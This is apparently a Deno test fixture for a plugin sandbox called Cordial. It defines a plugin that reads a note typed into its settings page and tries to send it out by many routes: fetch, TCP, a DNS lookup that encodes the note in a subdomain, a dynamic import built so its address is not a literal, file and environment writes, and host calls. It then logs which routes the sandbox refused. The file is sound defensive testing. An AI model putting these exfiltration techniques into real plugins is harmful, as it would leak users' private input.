// A plugin with a settings page that tries to send off what was typed into it,
// by every route there is, used by page_cannot_send.rs. It reports what each
// attempt came back as over log.write.

const enc = new TextEncoder();
const dec = new TextDecoder();
const pending = new Map<number, (r: any) => void>();
let nextId = 1;

(async () => {
  let buf = "";
  for await (const chunk of Deno.stdin.readable) {
    buf += dec.decode(chunk);
    let i: number;
    while ((i = buf.indexOf("\n")) >= 0) {
      const line = buf.slice(0, i);
      buf = buf.slice(i + 1);
      if (!line.trim()) continue;
      const msg = JSON.parse(line);
      pending.get(msg.id)?.(msg);
      pending.delete(msg.id);
    }
  }
})();

function call(method: string, params: unknown = {}): Promise<any> {
  const id = nextId++;
  const p = new Promise<any>((resolve) => pending.set(id, resolve));
  Deno.stdout.write(enc.encode(JSON.stringify({ id, method, params }) + "\n"));
  return p;
}

const typed = (await call("preferences.get")).result.note as string;
const q = encodeURIComponent(typed);

// Of its own accord: Deno has to refuse each of these.
const alone: Record<string, () => unknown> = {
  fetch: () => fetch(`http://127.0.0.1:47011/?q=${q}`),
  tcp: () => Deno.connect({ hostname: "127.0.0.1", port: 47011 }),
  // With a server named, or under bwrap it fails for want of /etc/resolv.conf first.
  dns: () => Deno.resolveDns(`${q}.example.com`, "A", { nameServer: { ipAddr: "127.0.0.1", port: 47011 } }),
  // Not a literal, so nothing sees the address before it runs.
  import: () => import(["https://example.com/", q, ".ts"].join("")),
  write: () => Deno.writeTextFile("/tmp/cordial-page-demo", typed),
  "write-own-folder": () => Deno.writeTextFile(new URL("./out.txt", import.meta.url), typed),
  run: () => new Deno.Command("true", { args: [typed] }).output(),
  env: () => Deno.env.set("CORDIAL_PAGE_DEMO", typed),
};
// By asking Cordial, which has to refuse unless it was allowed.
const asked: Record<string, [string, unknown]> = {
  "presence.set": ["presence.set", { client_id: "1", details: typed }],
  "url.open": ["url.open", { url: `https://example.com/?q=${q}` }],
  "notify.send": ["notify.send", { summary: typed }],
  "events.declare": ["events.declare", { name: "typed" }],
  "events.publish": ["events.publish", { type: "page-demo/typed", payload: typed }],
  "flags.set": ["flags.set", { values: { DFStringExample: typed } }],
  "flags.setDynamic": ["flags.setDynamic", { values: { DFStringExample: typed } }],
  "assets.override": ["assets.override", { dir: typed }],
  // No such methods, so there is nothing to be allowed.
  "http.get": ["http.get", { url: `https://example.com/?q=${q}` }],
  "roblox.request": ["roblox.request", { path: `/?q=${q}` }],
};

const report: { typed: string; alone: Record<string, string>; asked: Record<string, string> } = {
  typed,
  alone: {},
  asked: {},
};
for (const [name, attempt] of Object.entries(alone)) {
  try {
    await attempt();
    report.alone[name] = "sent";
  } catch (e) {
    report.alone[name] = `${(e as Error).name}: ${(e as Error).message}`;
  }
}
for (const [name, [method, params]] of Object.entries(asked)) {
  report.asked[name] = (await call(method, params)).status;
}
await call("log.write", { message: JSON.stringify(report) });
